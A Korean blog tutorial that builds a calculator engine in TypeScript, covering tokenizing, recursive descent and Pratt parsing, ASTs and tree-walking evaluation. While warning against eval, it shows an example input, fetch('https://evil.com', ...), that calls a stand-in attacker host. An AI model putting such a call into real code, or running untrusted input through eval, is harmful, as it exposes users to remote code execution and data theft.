---
series: building-from-first-principles
seriesOrder: 1
title: "계산기 엔진 만들기"
description: "계산기 엔진은 파서의 핵심 구조와 언어 설계의 트레이드오프를 배우기에 가장 작으면서도 충분히 현실적인 구현 과제입니다."
thesis: "프로그래밍 언어를 이해하려면 거대한 컴파일러보다 계산기 엔진을 먼저 직접 만드는 편이 효과적입니다."
counterargument: "계산기는 타입 시스템, 최적화, 코드 생성이 없어 실제 언어 처리기의 복잡성을 대표하지 못한다는 반론이 가능합니다."
publishedAt: "2026-07-07"
updatedAt: "2026-08-28"
verifiedAt: "2026-08-28"
tags: [parser, language, math, typescript]
status: experimental
publicationStatus: published
sourceUrl: https://github.com/kciter/kciter.github.io/blob/develop/src/drafts/2026/2026-07-07-building-calculator-engine.mdx
---

[Soulver](https://soulver.app/)라는 앱이 있다. 메모장처럼 생긴 화면에 "커피 4,500원 × 3 + 버스 1,500원"이라고 적으면 오른쪽에 15,000원이 나타난다. "3km + 200m"라고 적으면 3.2km가 나오고, 위에서 계산한 값을 아래 줄에서 변수처럼 가져다 쓸 수도 있다. 처음 써보면 마술 같지만, 조금 지나면 다른 궁금증이 생긴다. 저 문자열은 대체 어떤 과정을 거쳐 답이 되는 걸까?

이 질문은 생각보다 넓은 곳에 닿아 있다. 엑셀의 수식 입력줄, Notion의 formula 필드, 구글 검색창에 "3 \* 27"을 치면 나오는 계산기, JavaScript 진영에서 널리 쓰이는 [mathjs](https://mathjs.org/) 라이브러리. 전부 같은 문제를 풀고 있다. **사람이 쓴 수식 문자열을 받아서 계산 결과를 돌려주는 것.** 이런 물건을 이 글에서는 계산기 엔진이라고 부르겠다.

이번 글에서는 계산기 엔진을 바닥부터 만들어본다. 미리 말해두자면 목표는 프로덕션에서 쓸 물건이 아니다. 실무라면 mathjs를 쓰는 편이 낫다. 그런데도 직접 만들어볼 가치가 충분한 이유는, 계산기 엔진이 사실상 **프로그래밍 언어의 축소판**이기 때문이다. 문자열을 토큰으로 쪼개고, 토큰을 트리로 엮고, 트리를 순회하며 실행하는 이 구조는 TypeScript 컴파일러에도, SQL 파서에도, 우리가 매일 쓰는 린터에도 똑같이 들어 있다. 컴파일러 수업 한 학기 분량의 뼈대를 계산기라는 만만한 크기로 익힐 수 있는 셈이다.

예전에 [난해한 프로그래밍 언어 만들어보기](/posts/crafting-esolang/)에서 Brainfuck 인터프리터를 만든 적이 있는데, 그때는 문법이 워낙 단순해서(문자 하나가 명령 하나였다) 파서라고 부를 만한 것이 필요 없었다. 이번에는 우선순위와 괄호와 함수가 있는 진짜 문법을 다룬다. 언어는 TypeScript를 쓰고, 외부 라이브러리는 하나도 쓰지 않는다. 글에 나오는 코드는 전부 실제로 실행해 확인한 것이다.

## 문자열은 아직 아무것도 아니다

시작하기 전에 문제를 정확히 해두자. 우리가 받는 입력은 `"1 + 2 * 3"`이라는 문자열이다. 컴퓨터 입장에서 이것은 그냥 문자 아홉 개가 늘어선 배열이다. `'1'`, `' '`, `'+'`, `' '`, `'2'`, ... 여기에는 "더하기"도 "곱하기"도 없다. 숫자 7로 가려면 이 문자 배열에 구조를 부여해야 한다.

JavaScript 개발자라면 이 시점에 한 가지 유혹이 스친다. `eval("1 + 2 * 3")`을 부르면 7이 나온다. 실제로 "javascript calculator"를 검색하면 `eval`로 만든 예제가 지금도 수두룩하다. 하지만 이 길은 금방 막힌다.

첫째, 보안 문제다. `eval`은 수식만 실행하는 것이 아니라 **모든 JavaScript 코드를 실행한다.** 사용자가 입력창에 `fetch('https://evil.com', ...)`을 넣으면 그대로 실행된다. 어드민에 수식 필드를 넣어달라는 요청을 받고 `eval`을 썼다가는 수식 필드가 아니라 원격 코드 실행 취약점을 납품하게 된다.

둘째, 문법을 통제할 수 없다. `10% of 80`이나 `3km + 200m`는 JavaScript 문법이 아니므로 `eval`은 에러를 낼 뿐이고, 계산기다운 기능을 하나라도 넣으려는 순간 남의 언어를 빌려 쓰는 방식은 끝난다. 문법을 통제할 수 없다는 것은 곧 에러도 통제할 수 없다는 뜻이기도 하다. 사용자가 `(1 + 2`라고 입력했을 때 "괄호가 닫히지 않았습니다, 3번째 위치"라고 알려주고 싶어도, `eval`이 던지는 `SyntaxError: Unexpected end of input`을 받아서 보여주는 것이 최선이다.

셋째, 숫자 표현을 통제할 수 없다. `eval("0.1 + 0.2")`는 `0.30000000000000004`를 돌려준다. 이것이 왜 그런지, 그리고 계산기에서 왜 치명적인지는 뒤에서 길게 다룬다.

그래서 직접 만든다. 다행히 이 문제는 이미 반세기 넘게 연구된 분야고, 정석 구조가 있다. 거의 모든 언어 처리기는 다음 세 단계로 움직인다.

1. **토큰화(tokenization)**: 문자의 나열을 의미 있는 단어 단위로 묶는다. `"12 + 3.5"` → `[12] [+] [3.5]`
2. **파싱(parsing)**: 단어의 나열을 문법 구조, 즉 트리로 엮는다. `1 + 2 * 3` → "1과 (2 곱하기 3)의 합"
3. **평가(evaluation)**: 트리를 순회하며 실제 계산을 수행한다. → `7`

사람이 수식을 읽는 과정과 정확히 같다. 우리도 `12+3`을 볼 때 "일, 이, 더하기, 삼"이라는 글자로 읽지 않고 "십이 더하기 삼"이라는 단어로 읽는다(토큰화). 그다음 곱셈을 덧셈보다 먼저 묶고(파싱), 마지막으로 계산한다(평가). 이제 이 세 단계를 하나씩 만들어보자.

## 토큰화: 글자를 단어로 묶는다

첫 단계는 문자 배열을 토큰(token)의 배열로 바꾸는 일이다. 토큰은 문법적으로 의미를 갖는 최소 단위다. 숫자 하나, 연산자 하나, 괄호 하나가 각각 토큰이다. 이 일을 하는 코드를 토크나이저(tokenizer) 또는 렉서(lexer)라고 부른다.[^1]

[^1]: 어휘(lexical) 분석을 한다고 해서 렉서다. 토크나이저, 렉서, 스캐너 모두 거의 같은 뜻으로 쓰인다.

먼저 토큰의 생김새를 정한다.

```typescript
type TokenType =
  "number" | "ident" | "op" | "lparen" | "rparen" | "comma" | "eof";

interface Token {
  type: TokenType;
  value: string;
  pos: number; // 원본 문자열에서의 시작 위치
}
```

`pos`를 눈여겨보자. 지금 당장은 쓸모가 없지만, 나중에 에러가 났을 때 "위치 5의 문자를 이해할 수 없다"라고 알려주려면 각 토큰이 원본 어디에서 왔는지 기억하고 있어야 한다. 좋은 에러 메시지를 만들려면 이렇게 파이프라인의 첫 단계부터 위치 정보를 흘려보내 마지막까지 전달해야 한다.

`eof`(end of file)는 입력의 끝을 나타내는 가짜 토큰이다. 이런 걸 왜 만드나 싶겠지만, 파서가 "다음 토큰"을 들여다볼 때마다 배열 범위를 검사하는 대신 항상 마지막에 `eof`가 있다고 믿을 수 있으면 코드가 눈에 띄게 단순해진다.

토크나이저 본체는 문자열을 앞에서부터 한 글자씩 읽으며 상태에 따라 토큰을 만들어내는 반복문이다.

```typescript
function tokenize(input: string): Token[] {
  const tokens: Token[] = [];
  let i = 0;

  while (i < input.length) {
    const ch = input[i];

    // 공백은 토큰이 아니다. 그냥 지나간다.
    if (ch === " " || ch === "\t") {
      i++;
      continue;
    }

    // 숫자: 연속된 숫자를 소수점 하나까지 포함해 통째로 읽는다
    if (isDigit(ch)) {
      const start = i;
      while (i < input.length && isDigit(input[i])) i++;
      if (input[i] === "." && isDigit(input[i + 1])) {
        i++; // 소수점
        while (i < input.length && isDigit(input[i])) i++;
      }
      tokens.push({
        type: "number",
        value: input.slice(start, i),
        pos: start,
      });
      continue;
    }

    // 이름: 변수나 함수 이름이 될 글자 덩어리
    if (isLetter(ch)) {
      const start = i;
      while (i < input.length && (isLetter(input[i]) || isDigit(input[i]))) i++;
      tokens.push({
        type: "ident",
        value: input.slice(start, i),
        pos: start,
      });
      continue;
    }

    // 연산자와 구분자
    if ("+-*/^".includes(ch)) {
      tokens.push({ type: "op", value: ch, pos: i });
      i++;
      continue;
    }
    if (ch === "(") {
      tokens.push({ type: "lparen", value: ch, pos: i });
      i++;
      continue;
    }
    if (ch === ")") {
      tokens.push({ type: "rparen", value: ch, pos: i });
      i++;
      continue;
    }
    if (ch === ",") {
      tokens.push({ type: "comma", value: ch, pos: i });
      i++;
      continue;
    }

    throw new Error(`이해할 수 없는 문자 '${ch}' (위치 ${i})`);
  }

  tokens.push({ type: "eof", value: "", pos: input.length });
  return tokens;
}
```

`isDigit`과 `isLetter`는 문자 하나를 판별하는 한 줄짜리 도우미다.

```typescript
const isDigit = (ch: string) => ch >= "0" && ch <= "9";
const isLetter = (ch: string) => /[a-zA-Z가-힣_]/.test(ch);
```

`isLetter`가 한글을 허용한다는 점을 기억해두자. 나중에 한글 변수명이 공짜로 생긴다. 토크나이저 코드가 길어 보여도 하는 일은 단순하다. 현재 문자를 보고 어떤 종류의 토큰이 시작되는지 판단한 다음, 그 토큰이 계속되는 동안 문자를 이어 붙인다.

여기서 중요한 규칙이 하나 숨어 있다. `12`를 만나면 토큰 `1`과 `2`가 아니라 토큰 `12` 하나를 만들어야 한다. 즉 **가능한 한 길게 읽는다.** 이 규칙을 최장 일치(maximal munch)라고 부른다.[^2] 소수점 처리도 같은 원리다. `3.5`를 읽을 때 숫자를 읽다가 소수점을 만나면, 소수점 뒤에 숫자가 이어지는지 확인하고 이어진다면 계속 읽는다. 덕분에 `3.5`는 토큰 하나가 되고, `3.`처럼 어정쩡한 입력은 숫자 `3` 뒤에 알 수 없는 문자가 온 것으로 처리된다.

[^2]: C++에서 `a+++b`가 `a++ + b`로 해석되는 것도, `x<<=2`가 `<<=` 하나로 읽히는 것도 이 규칙 때문이다.

아래에서 직접 확인해보자. 수식을 입력하면 토크나이저가 만들어내는 토큰이 실시간으로 표시된다.

한 가지 궁금할 수 있다. 왜 토큰화를 따로 하는가? 파서가 문자를 직접 읽으면 안 되나? 물론 가능하고 실제로 그렇게 만든 처리기도 있다. 하지만 단계를 나누면 각 단계가 다루는 문제가 깨끗하게 갈린다. 토큰화는 "12와 1, 2를 구분하는" 문제고, 파싱은 "곱셈을 덧셈보다 먼저 묶는" 문제다. 앞의 것은 정규 표현식 수준의 도구로 풀리지만, 뒤의 것은 그렇지 않다. 괄호는 얼마든지 중첩될 수 있는데, 정규 표현식으로는 "여는 괄호와 닫는 괄호의 짝이 맞는지"를 검사할 수 없기 때문이다.[^3] 성격이 다른 두 문제를 한 코드에 섞지 않으려고 단계를 나누는 것이다.

[^3]: 형식 언어 이론의 언어로 말하면 토큰은 정규 언어(regular language)이고 수식 문법은 문맥 자유 언어(context-free language)다. 정규 표현식은 이름 그대로 정규 언어까지만 다룰 수 있다는 것이 촘스키 위계(Chomsky hierarchy)가 알려주는 사실이다.

## 우선순위는 트리 모양의 문제다

토큰 배열 `[1] [+] [2] [*] [3]`을 얻었다. 이제 이것을 계산하면 될 것 같지만, 왼쪽부터 차례로 계산하면 `(1 + 2) * 3 = 9`가 나와버린다. 정답은 7이다. 곱셈을 먼저 해야 한다는 것을 우리는 알지만, 토큰 배열은 그 사실을 담을 수 없다. 배열은 납작하기 때문이다.

필요한 것은 구조다. `1 + 2 * 3`이라는 수식의 진짜 모습은 "1과, '2 곱하기 3'의 결과를 더한 것"이다. 문장으로 쓰니 벌써 계층이 생겼다. 이 계층을 그대로 자료구조로 옮기면 트리가 된다.

```
      (+)                (*)
     /   \              /   \
    1    (*)         (+)     3
        /   \       /   \
       2     3     1     2

   1 + 2 * 3      (1 + 2) * 3
```

왼쪽 트리에서 곱셈은 덧셈의 자식이다. 트리를 아래에서 위로 계산하면 곱셈이 먼저 계산될 수밖에 없다. 오른쪽 트리는 괄호를 친 경우로, 이번에는 덧셈이 아래에 있다. **연산자 우선순위란 결국 누가 트리의 아래쪽에 놓이느냐의 문제다.** 우선순위가 높은 연산자일수록 아래에(먼저 계산되게), 낮은 연산자일수록 위에(나중에 계산되게) 놓인다. 괄호는 우선순위 규칙을 무시하고 트리 모양을 강제로 바꾸는 장치일 뿐이다.

이런 트리를 추상 구문 트리(AST, Abstract Syntax Tree)라고 부른다. "추상"이 붙는 이유는 계산에 필요 없는 것들을 버렸기 때문이다. 괄호 토큰은 트리 모양에 반영되고 나면 버려지고, 공백이 몇 칸이었는지도 남지 않아 구조만 남는다.[^4]

[^4]: 반대로 괄호와 공백까지 전부 보존하는 트리는 구체 구문 트리(CST, concrete syntax tree)라고 한다. 계산기에는 필요 없지만, 수정하지 않은 코드를 원본 그대로 되돌려줘야 하는 IDE의 리팩터링 도구나 recast 같은 코드 변환기에는 이런 정보가 필요하다.

우리 계산기의 AST 노드를 TypeScript 타입으로 정의하면 다음과 같다. 다섯 종류면 충분하다.

```typescript
type Node =
  | { type: "num"; value: number } // 3.5
  | { type: "ident"; name: string } // pi
  | { type: "unary"; op: string; operand: Node } // -x
  | { type: "binary"; op: string; left: Node; right: Node } // a + b
  | { type: "call"; name: string; args: Node[] }; // max(a, b)
```

`binary` 노드의 `left`와 `right`가 다시 `Node`라는 점이 핵심이다. 노드 안에 노드가 들어가는 재귀적 정의라서 아무리 복잡한 수식도 담을 수 있다. `1 + 2 * 3`은 이렇게 표현된다.

```typescript
{
  type: 'binary', op: '+',
  left: { type: 'num', value: 1 },
  right: {
    type: 'binary', op: '*',
    left: { type: 'num', value: 2 },
    right: { type: 'num', value: 3 },
  },
}
```

우선순위 말고 결정할 것이 하나 더 있다. `10 - 4 - 3`은 어떻게 묶어야 할까? `(10 - 4) - 3 = 3`과 `10 - (4 - 3) = 9`는 답이 다르다. 우리가 학교에서 배운 규칙은 왼쪽부터, 즉 `(10 - 4) - 3`이다. 이렇게 같은 우선순위의 연산자가 이어질 때 왼쪽부터 묶는 것을 좌결합(left-associative)이라고 한다. 대부분의 연산자는 좌결합이지만 예외가 있다. 거듭제곱 `2 ^ 3 ^ 2`는 관례상 `2 ^ (3 ^ 2) = 512`로, 오른쪽부터 묶는다(우결합).[^5] 결합 방향 역시 트리 모양의 문제다. 좌결합은 트리가 왼쪽으로 자라고, 우결합은 오른쪽으로 자란다.

[^5]: 수학 표기에서 지수는 위첨자로 겹쳐 쓰는데, 그 표기를 읽는 자연스러운 순서가 위(오른쪽)에서부터이기 때문에 이 관례가 생겼다. Python의 `**`를 비롯해 대부분의 언어가 이 관례를 따르지만 엑셀은 좌결합이라 `=2^3^2`가 64다. 참고로 엑셀의 `=-2^2`는 4인데, 단항 마이너스가 거듭제곱보다 세기 때문이다.

아래 데모에서 수식이 어떤 트리가 되는지 확인할 수 있다. `1 + 2 * 3`과 `(1 + 2) * 3`, 그리고 `2 ^ 3 ^ 2`를 넣어보자.

이제 문제가 명확해졌다. **납작한 토큰 배열을 우선순위와 결합 방향에 맞는 트리로 바꾸는 것.** 이 일을 하는 코드가 파서다.

::simulation{type="calculator"}

## 문법을 코드로 옮기면 파서가 된다

파서를 짜기 전에, 우리 계산기가 받아들일 수식이 무엇인지부터 적어보자. 언어의 문법을 적는 표준 표기법이 있다. BNF(Backus-Naur Form)라고 부르는데, 1960년 ALGOL 60이라는 언어의 보고서에서 쓰이며 정착한 이래 지금까지 쓰이고 있다.[^6] 우리 계산기의 문법은 다음과 같다.

[^6]: 존 배커스(John Backus)가 1959년에 고안하고 페터 나우르(Peter Naur)가 ALGOL 60 보고서에서 다듬었다. 두 사람 모두 훗날 튜링상을 받았다.

```
expression := term (("+" | "-") term)*
term       := factor (("*" | "/") factor)*
factor     := "-" factor | power
power      := primary ("^" factor)?
primary    := NUMBER | IDENT | IDENT "(" args ")" | "(" expression ")"
```

읽는 법은 간단하다. `:=`의 왼쪽은 규칙의 이름이고 오른쪽은 그 정의다. `|`는 "또는", `*`는 "0번 이상 반복", `?`는 "있어도 되고 없어도 된다"는 뜻이다. 첫 줄을 우리말로 풀면 "수식(expression)이란 항(term)이 하나 있고, 그 뒤에 '+나 - 다음에 항'이 0번 이상 반복되는 것"이다.

이 다섯 줄에는 앞 장에서 이야기한 우선순위와 결합 방향이 전부 들어 있다. 요령은 **우선순위가 낮은 것부터 위에 적고, 각 규칙이 자기보다 한 단계 높은 규칙을 부품으로 쓰게 하는 것**이다. expression(덧셈 수준)은 term(곱셈 수준)들로 이루어지고, term은 factor들로 이루어진다. 덧셈의 부품이 곱셈이므로, 곱셈이 언제나 트리의 더 깊은 곳에 만들어진다. 우선순위가 문법의 층으로 표현된 것이다.

그리고 `primary`의 마지막 항목을 보자. 괄호 안에는 `expression`, 즉 문법의 맨 꼭대기가 다시 나온다. 문법이 자기 자신을 참조하는 이 재귀 덕분에 `((1 + 2) * (3 + 4))` 같은 무한 중첩이 다섯 줄 문법으로 처리된다.

이제 놀랄 차례다. 이 문법은 그대로 코드가 된다. **규칙 하나가 함수 하나가 된다.** 규칙이 다른 규칙을 참조하면 함수가 그 함수를 호출하고, 문법이 재귀하면 함수도 재귀한다. 이런 파서를 재귀 하강 파서(recursive descent parser)라고 부른다. 문법의 꼭대기에서 출발해 아래로 내려가며(하강) 재귀하기 때문이다.

파서의 뼈대부터 만들자. 파서는 토큰 배열과 "지금 몇 번째 토큰을 보고 있는지"를 들고 다닌다.

```typescript
class Parser {
  private tokens: Token[];
  private current = 0;

  constructor(tokens: Token[]) {
    this.tokens = tokens;
  }

  private peek(): Token {
    // 현재 토큰을 확인만 한다
    return this.tokens[this.current];
  }

  private next(): Token {
    // 현재 토큰을 소비하고 다음으로 넘어간다
    return this.tokens[this.current++];
  }

  private expect(type: TokenType): Token {
    // 기대한 토큰이 아니면 에러
    const token = this.peek();
    if (token.type !== type) {
      throw new Error(
        `${type}이 와야 하는데 '${token.value || "입력 끝"}'을 만났다 (위치 ${token.pos})`,
      );
    }
    return this.next();
  }
}
```

`peek`은 훔쳐보기만 하고 `next`는 소비한다. 파서 전체가 이 두 동작의 조합이다. 이제 문법 규칙을 위에서부터 함수로 옮긴다.

```typescript
// expression := term (("+" | "-") term)*
private expression(): Node {
  let left = this.term();
  while (this.peek().type === 'op' && (this.peek().value === '+' || this.peek().value === '-')) {
    const op = this.next().value;
    const right = this.term();
    left = { type: 'binary', op, left, right };
  }
  return left;
}
```

문법의 `(... term)*` 반복이 while 루프가 됐다. 이 루프의 마지막 줄을 잘 보자. 새 노드를 만들 때 지금까지 만든 `left`를 왼쪽 자식으로 넣는다. `10 - 4 - 3`을 처리하면 첫 바퀴에서 `(10 - 4)`가 만들어지고, 두 번째 바퀴에서 그 전체가 왼쪽 자식으로 들어가 `((10 - 4) - 3)`이 된다. 트리가 왼쪽으로 자란다. **좌결합이 반복문 한 줄에서 나온 것이다.**

여기서 잠깐, 왜 문법을 `expression := expression "+" term`처럼 적지 않았는지 짚고 가자. 수학적으로는 그쪽이 더 자연스러워 보인다. 하지만 그 규칙을 그대로 함수로 옮기면 `expression()`의 첫 줄이 `this.expression()`이 된다. 토큰을 하나도 소비하지 않고 자기 자신을 부르니 무한 재귀다. 이것을 좌재귀(left recursion) 문제라고 하는데, 재귀 하강 파서의 유명한 아킬레스건이다. 좌재귀 문법을 반복문 형태로 고쳐 쓰는 것이 방금 본 while 루프였다.

`term`은 `expression`과 판박이니 건너뛰고, 나머지 규칙을 보자.

```typescript
// factor := "-" factor | power
private factor(): Node {
  if (this.peek().type === 'op' && this.peek().value === '-') {
    this.next();
    return { type: 'unary', op: '-', operand: this.factor() };
  }
  return this.power();
}

// power := primary ("^" factor)?   — 오른쪽 재귀라서 우결합이 된다
private power(): Node {
  const base = this.primary();
  if (this.peek().type === 'op' && this.peek().value === '^') {
    this.next();
    const exponent = this.factor();
    return { type: 'binary', op: '^', left: base, right: exponent };
  }
  return base;
}
```

`factor`가 단항 마이너스를 처리한다. `-`를 만나면 소비하고 다시 `factor`를 부르므로 `--3` 같은 입력도 자연스럽게 처리된다. `power`는 결이 다르다. 좌결합을 만들 때는 반복문을 썼지만, 여기서는 `^` 뒤에서 재귀를 한다. `2 ^ 3 ^ 2`를 처리하면 지수 자리에서 다시 파싱이 일어나 `3 ^ 2`가 먼저 묶인다. **오른쪽 재귀는 우결합을 만든다.** 참고로 지수 자리가 `primary`가 아니라 `factor`인 것은 `2 ^ -3`처럼 지수에 단항 마이너스가 오는 입력을 받기 위해서다. `factor`는 다시 `power`로 내려오므로 우결합은 그대로 성립한다.

마지막으로 `primary`. 숫자, 이름, 함수 호출, 괄호를 처리한다.

```typescript
// primary := NUMBER | IDENT | IDENT "(" args ")" | "(" expression ")"
private primary(): Node {
  const token = this.peek();

  if (token.type === 'number') {
    this.next();
    return { type: 'num', value: parseFloat(token.value) };
  }

  if (token.type === 'ident') {
    this.next();
    if (this.peek().type === 'lparen') {   // 이름 뒤에 괄호가 오면 함수 호출
      this.next();
      const args: Node[] = [];
      if (this.peek().type !== 'rparen') {
        args.push(this.expression());
        while (this.peek().type === 'comma') {
          this.next();
          args.push(this.expression());
        }
      }
      this.expect('rparen');
      return { type: 'call', name: token.value, args };
    }
    return { type: 'ident', name: token.value };
  }

  if (token.type === 'lparen') {
    this.next();
    const node = this.expression();   // 괄호 안에서 문법의 꼭대기로 되돌아간다
    this.expect('rparen');
    return node;
  }

  throw new Error(`숫자나 괄호가 와야 하는데 '${token.value || '입력 끝'}'을 만났다 (위치 ${token.pos})`);
}
```

괄호 처리가 세 줄이라는 점에 주목하자. 여는 괄호를 소비하고, `expression()`을 다시 부르고, 닫는 괄호를 확인한다. 중첩 깊이를 세는 카운터도, 스택 관리도 없다. 문법의 재귀가 함수 호출 스택의 재귀로 그대로 옮겨졌기 때문에, **괄호 중첩은 호출 스택이 공짜로 처리해준다.**

에러 처리도 이미 들어 있다. `(1 + 2`를 파싱하면 `expect('rparen')`이 "rparen이 와야 하는데 '입력 끝'을 만났다 (위치 6)"라는 에러를 던진다. 토크나이저에서부터 흘려보낸 `pos` 덕분에 위치까지 정확하다. 파싱이 끝났는데 토큰이 남아 있는 경우(`1 2` 같은 입력)도 잡아야 하는데, 최상위에서 `eof`를 확인하면 된다.

여기까지 만든 파서는 실제로 동작한다. `1 + 2 * 3`을 넣으면 앞 장에서 손으로 그린 것과 똑같은 트리가 나온다. 앞의 AST 데모가 바로 이 파서를 브라우저에서 실행한 것이다.

## 연산자를 표 한 줄로: Pratt 파싱

재귀 하강 파서는 훌륭하다. 문법이 코드에 그대로 보이고, 디버깅도 쉽다. mathjs의 파서도 손으로 쓴 재귀 하강이다. 그런데 한 가지 거슬리는 점이 있다. 비교 연산자 `<`를 추가하고 싶다고 하자. 덧셈보다 우선순위가 낮으므로 `expression` 위에 `comparison` 규칙을 새로 만들고, 함수를 하나 더 짜고, 기존 최상위 호출부를 전부 바꿔야 한다. 우선순위 단계 하나가 함수 하나이기 때문에, **우선순위 구조를 바꾸는 일이 코드 구조를 바꾸는 일이 된다.** 실제 언어처럼 우선순위가 열 단계쯤 되면 거의 같은 모양의 함수가 열 개 생기고, 수식 하나를 파싱할 때마다 열 단계의 함수 호출을 통과해야 한다.

이 문제를 우아하게 푸는 방법이 1973년부터 알려져 있다. 본 프랫(Vaughan Pratt)이 제안한 방식이라 Pratt 파싱이라고 부르고, 우선순위 등반(precedence climbing)이라는 거의 같은 기법도 있다.[^7] 스택 두 개로 비슷한 일을 하는 다익스트라의 셔닝 야드(shunting-yard) 알고리즘도 고전으로 꼽히지만, 여기서는 재귀 하강에서 한 걸음만 옮기면 되는 Pratt 방식을 따라간다. 핵심 아이디어는 우선순위를 문법 구조가 아니라 **숫자**로 표현하는 것이다.

[^7]: 프랫의 1973년 논문 제목은 "Top Down Operator Precedence"다. 오랫동안 널리 쓰이지 않다가 더글러스 크록포드(Douglas Crockford)가 JSLint를 이 방식으로 만들고 2007년에 소개 글을 쓰면서 유명해졌다. 이 장의 구성은 matklad의 글 "Simple but Powerful Pratt Parsing"에서 빌려온 것이다.

연산자마다 결합력(binding power)이라는 숫자를 준다. 피연산자를 얼마나 세게 잡아당기는지를 나타내는 값이다. `1 + 2 * 3`에서 가운데의 2를 보자. 왼쪽에서는 `+`가, 오른쪽에서는 `*`가 2를 잡아당기고 있다.

```
1   +   2   *   3
  10↑   ↑20        ← 2를 당기는 힘
```

`*`의 힘이 세므로 2는 `*`에게 간다. 줄다리기에서 이긴 쪽과 먼저 묶이는 것이다. 이것이 우선순위의 전부다. 결합 방향도 같은 방식으로 표현할 수 있다. 연산자에게 왼손 힘과 오른손 힘을 따로 주면 된다.

```typescript
// [왼쪽 힘, 오른쪽 힘] — 왼쪽 힘 < 오른쪽 힘이면 좌결합, 반대면 우결합
const BINDING_POWER: Record<string, [number, number]> = {
  "+": [10, 11],
  "-": [10, 11],
  "*": [20, 21],
  "/": [20, 21],
  "^": [31, 30], // 우결합
};
```

`10 - 4 - 3`에서 가운데 4를 보자. 왼쪽 `-`는 오른손(11)으로, 오른쪽 `-`는 왼손(10)으로 4를 당긴다. 11이 이기므로 4는 왼쪽 `-`와 묶여 `(10 - 4)`가 된다. 좌결합이다. `^`는 반대로 왼손(31)이 오른손(30)보다 세므로, `2 ^ 3 ^ 2`의 3은 오른쪽 `^`에게 끌려가 `3 ^ 2`가 먼저 묶인다. 우결합이다. 앞 장에서 반복문과 재귀로 표현했던 결합 방향이 여기서는 숫자 두 개의 대소 관계에 담겨 있다.

이 아이디어를 실행하는 엔진은 함수 하나다.

```typescript
private parseExpression(minBp: number): Node {
  let left = this.parsePrefix();   // 숫자, 이름, 괄호, 단항 마이너스

  while (true) {
    const token = this.peek();
    if (token.type !== 'op') break;

    const bp = BINDING_POWER[token.value];
    if (!bp || bp[0] < minBp) break;   // 내 기준보다 약한 연산자면 멈춘다

    this.next();
    const right = this.parseExpression(bp[1]);   // 오른손 힘을 기준으로 재귀
    left = { type: 'binary', op: token.value, left, right };
  }

  return left;
}
```

`minBp`는 "이 힘보다 약한 연산자를 만나면 멈춰라"라는 기준선이다. 최초 호출은 `parseExpression(0)`으로, 아무 연산자나 다 받겠다는 뜻이다. `1 + 2 * 3`을 따라가 보자.

1. `parseExpression(0)`: 1을 읽는다. `+`(왼손 10)는 기준선 0보다 세므로 진행. 오른쪽을 `parseExpression(11)`로 파싱한다.
2. `parseExpression(11)`: 2를 읽는다. 다음 `*`(왼손 20)는 기준선 11보다 세므로 진행. 오른쪽을 `parseExpression(21)`로 파싱해 3을 얻고, `2 * 3` 노드를 만든다. 입력 끝이니 반환.
3. 바깥 호출이 `1 + (2 * 3)` 노드를 완성한다.

반대로 `1 * 2 + 3`이라면 2단계에서 기준선이 21이 되는데, 다음 연산자 `+`의 왼손 힘은 10이라 기준선을 넘지 못한다. 안쪽 호출은 2만 들고 반환하고, `1 * 2`가 먼저 묶인 뒤 바깥 루프가 `+`를 처리한다. 우선순위 단계가 몇 개든 함수는 이거 하나다.

빈칸으로 남겨둔 `parsePrefix`는 이항 연산자가 아닌 것들의 담당이다. 재귀 하강 파서의 `primary`에 단항 마이너스를 얹은 것과 같다.

```typescript
private parsePrefix(): Node {
  const token = this.next();

  if (token.type === 'number') {
    return { type: 'num', value: parseFloat(token.value) };
  }

  if (token.type === 'op' && token.value === '-') {
    // 단항 마이너스는 곱셈보다 세게, 거듭제곱보다 약하게
    return { type: 'unary', op: '-', operand: this.parseExpression(25) };
  }

  if (token.type === 'lparen') {
    const node = this.parseExpression(0);
    this.expect('rparen');
    return node;
  }

  // 이름과 함수 호출 처리는 재귀 하강의 primary와 동일하다
  // ...
}
```

단항 마이너스가 함수 계층이 아니라 25라는 숫자 하나로 처리된 점을 보자. 25는 곱셈(20)보다 세고 거듭제곱(31)보다 약한 힘이라, `-2 * 3`은 `(-2) * 3`이 되고 `-2 ^ 2`는 `-(2 ^ 2) = -4`가 된다. 대부분 언어의 관례 그대로다.

이제 연산자 추가가 얼마나 싸졌는지 확인해보자. 비교 연산자 `<`를 넣고 싶으면 토크나이저의 연산자 문자 목록, 우선순위 표, 그리고 잠시 뒤에 만들 평가기의 switch에 각각 한 줄씩 더하면 끝난다. 재귀 하강에서라면 함수를 새로 만들고 호출 구조를 바꿔야 했던 일이다.

```typescript
'<': [5, 6],                           // 우선순위 표에 한 줄
case '<': return left < right ? 1 : 0; // 평가기에 한 줄
```

```
1 + 2 < 2 * 3   // 1 (참: 3 < 6)
5 < 2 + 1       // 0 (거짓: 5 < 3)
```

덧셈보다 낮은 5라는 힘을 준 것만으로 `1 + 2 < 2 * 3`이 알아서 `(1 + 2) < (2 * 3)`으로 묶였다.

두 파서 중 무엇을 쓸지는 취향의 영역이다. 이 글의 계산기는 이후 장에서 Pratt 쪽을 확장해 나가겠지만, 재귀 하강으로 따라와도 아무 문제 없다. 참고로 만들 때는 두 파서에 같은 수식을 넣고 같은 트리가 나오는지 비교하는 테스트를 붙여두면 든든하다. 한쪽을 고치다 망가뜨려도 테스트가 바로 잡아준다.

## 트리를 걷는 인터프리터

파싱이 끝났으니 이제 계산이다. 세 단계 중 가장 쉬운 단계다. 트리 구조에 계산 순서가 이미 들어 있으므로, 트리를 재귀적으로 순회하며 각 노드가 시키는 일을 하면 된다.

```typescript
function evaluate(node: Node, env: Environment): number {
  switch (node.type) {
    case "num":
      return node.value;

    case "unary":
      return -evaluate(node.operand, env);

    case "binary": {
      const left = evaluate(node.left, env);
      const right = evaluate(node.right, env);
      switch (node.op) {
        case "+":
          return left + right;
        case "-":
          return left - right;
        case "*":
          return left * right;
        case "/":
          if (right === 0) throw new Error("0으로 나눌 수 없다");
          return left / right;
        case "^":
          return left ** right;
        default:
          throw new Error(`모르는 연산자: ${node.op}`);
      }
    }

    // ident와 call은 다음 장에서
  }
}
```

`binary` 케이스를 보자. 자식들을 먼저 계산하고(`evaluate` 재귀 호출) 그 결과를 연산자로 합친다. 자식을 먼저, 부모를 나중에 방문하는 이 순서를 후위 순회(post-order traversal)라고 한다. 자료구조 수업에서 배우고 어디 쓰나 싶었던 그 순회가 여기서 쓰인다. 이렇게 AST를 직접 걸으며 실행하는 프로그램을 트리 워킹 인터프리터(tree-walking interpreter)라고 부른다.

